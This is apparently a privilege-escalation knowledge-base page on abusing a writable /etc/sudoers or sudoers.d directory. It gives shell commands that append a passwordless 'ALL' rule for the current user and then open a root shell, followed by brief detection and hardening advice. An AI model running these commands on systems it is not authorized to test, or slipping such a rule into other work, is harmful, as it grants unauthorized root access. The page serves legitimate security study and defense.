# Writable sudoers Privilege Escalation

**If your user can write to `/etc/sudoers`, a file under `/etc/sudoers.d/`, or the `sudo`/`sudoers` files' directories, you can grant yourself passwordless root directly — no exploit required.** It is the most direct sudo escalation there is: sudo reads its policy from these files, so a single appended line is game over. This misconfiguration appears when an admin loosens permissions to "fix" an editing problem, or when a writable include directory is added to `/etc/sudoers`.

## Check writability

```bash
ls -l /etc/sudoers
ls -la /etc/sudoers.d/
# quick test:
[ -w /etc/sudoers ] && echo "WRITABLE: /etc/sudoers"
find /etc/sudoers.d -writable 2>/dev/null
```

Also check whether `/etc/sudoers` `#includedir`s a directory you can write to.

## Exploitation

Append a passwordless rule for yourself (or a drop-in file), then use it:

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers          # if /etc/sudoers is writable
# or, if /etc/sudoers.d is writable:
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/pwn
chmod 440 /etc/sudoers.d/pwn
sudo -l          # confirms the new rule
sudo su -        # root
```

Files in `/etc/sudoers.d/` must be `0440` and syntactically valid, or sudo ignores them — validate with `visudo -cf`. Clean up the drop-in afterwards.

## Detection and defenses

- **Detection:** modifications to `/etc/sudoers*` (auditd watch), new `sudoers.d` files, NOPASSWD rules appearing for non-admin users.
- **Defenses:** `/etc/sudoers` and `sudoers.d` must be root-owned `0440`/`0750`; edit only with `visudo`; auditd-watch the paths; never add a world-writable `#includedir`.

## Related
- [Sudo Privilege Escalation](Sudo-Privilege-Escalation.md) — the broader sudo-abuse hub
- [Critical Linux System File Permissions](../Permissions-in-Linux/Critical-Linux-System-File-Permissions.md) — the permission-misconfiguration class
- [Sudo Version and Policy Bypasses](Sudo-Version-and-Policy-Bypasses.md) — version-driven sudo bypasses
- [Linux Privilege Escalation](../README.md) — module MOC
